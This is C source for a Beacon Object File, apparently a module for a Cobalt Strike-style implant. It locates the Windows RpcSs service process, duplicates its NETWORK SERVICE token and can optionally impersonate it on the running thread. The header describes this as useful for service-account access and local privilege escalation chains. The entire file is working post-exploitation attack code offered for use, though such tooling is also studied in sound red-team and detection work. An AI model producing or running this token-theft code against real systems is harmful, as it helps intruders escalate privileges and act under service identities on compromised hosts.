/*
 * bof-rpcss-token [impersonate]
 *
 * Duplicate the token of the RPCSS service process.  RpcSs runs as
 * NT AUTHORITY\NETWORK SERVICE on current Windows and is reachable by any
 * user that can open the process; the duplicated token is useful for
 * service-account access and as a step in some local escalation chains.
 *
 * With `impersonate`, the token is applied to the current thread for the
 * remainder of the BOF, then reverted.
 *
 * Opening the process normally requires SeDebugPrivilege (admin).  The BOF
 * reports the actual token identity rather than assuming SYSTEM.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "tokenhelpers.h"

static DWORD service_pid(const char *name)
{
    SC_HANDLE scm, svc;
    SERVICE_STATUS_PROCESS sp;
    DWORD need = 0, pid = 0;

    scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_QUERY_STATUS);
    if (svc) {
        bof_memzero(&sp, sizeof(sp));
        if (ADVAPI32$QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO,
                                          (LPBYTE)&sp, sizeof(sp), &need))
            pid = sp.dwProcessId;
        ADVAPI32$CloseServiceHandle(svc);
    }
    ADVAPI32$CloseServiceHandle(scm);
    return pid;
}

void go(char *args, int alen)
{
    datap parser;
    char *mode = "";
    int mlen = 0;
    DWORD pid;
    HANDLE proc = NULL, tok = NULL, dup = NULL;
    char line[512];

    BeaconDataParse(&parser, args, alen);
    mode = BeaconDataExtract(&parser, &mlen);
    if (!mode) mode = "";

    BeaconPrintf(CALLBACK_OUTPUT, "================ RpcSs token ================\n");

    pid = service_pid("RpcSs");
    if (!pid) {
        bof_error_win32("QueryServiceStatusEx(RpcSs)", KERNEL32$GetLastError(),
                        "cannot resolve the RpcSs process id");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] RpcSs pid: %lu\n", (unsigned long)pid);

    proc = KERNEL32$OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc)
        proc = KERNEL32$OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!proc) {
        bof_error_win32("OpenProcess(RpcSs)", KERNEL32$GetLastError(),
                        "cannot open RpcSs; SeDebugPrivilege/admin is required");
        return;
    }

    if (!ADVAPI32$OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY |
                                   TOKEN_IMPERSONATE, &tok)) {
        bof_error_win32("OpenProcessToken(RpcSs)", KERNEL32$GetLastError(),
                        "cannot open the RpcSs token");
        KERNEL32$CloseHandle(proc);
        return;
    }

    if (!ADVAPI32$DuplicateTokenEx(tok, MAXIMUM_ALLOWED, NULL,
                                   SecurityImpersonation, TokenImpersonation,
                                   &dup)) {
        bof_error_win32("DuplicateTokenEx", KERNEL32$GetLastError(),
                        "cannot duplicate the RpcSs token");
        KERNEL32$CloseHandle(tok);
        KERNEL32$CloseHandle(proc);
        return;
    }

    bof_token_line(dup, line, sizeof(line));
    BeaconPrintf(CALLBACK_OUTPUT, "[+] duplicated token: %s\n", line);

    if (bof_stricmp(mode, "impersonate") == 0) {
        if (ADVAPI32$ImpersonateLoggedOnUser(dup)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] impersonating the duplicated token on this thread\n");
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] run follow-up actions in the same BOF/thread path; "
                         "the token is reverted below\n");
            if (ADVAPI32$RevertToSelf())
                BeaconPrintf(CALLBACK_OUTPUT, "[*] reverted to the original token\n");
            else
                bof_error_win32("RevertToSelf", KERNEL32$GetLastError(),
                                "the process token was not reverted");
        } else {
            bof_error_win32("ImpersonateLoggedOnUser", KERNEL32$GetLastError(),
                            "cannot impersonate the duplicated token");
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] pass `impersonate` to apply the token to this thread\n");
    }

    KERNEL32$CloseHandle(dup);
    KERNEL32$CloseHandle(tok);
    KERNEL32$CloseHandle(proc);
}
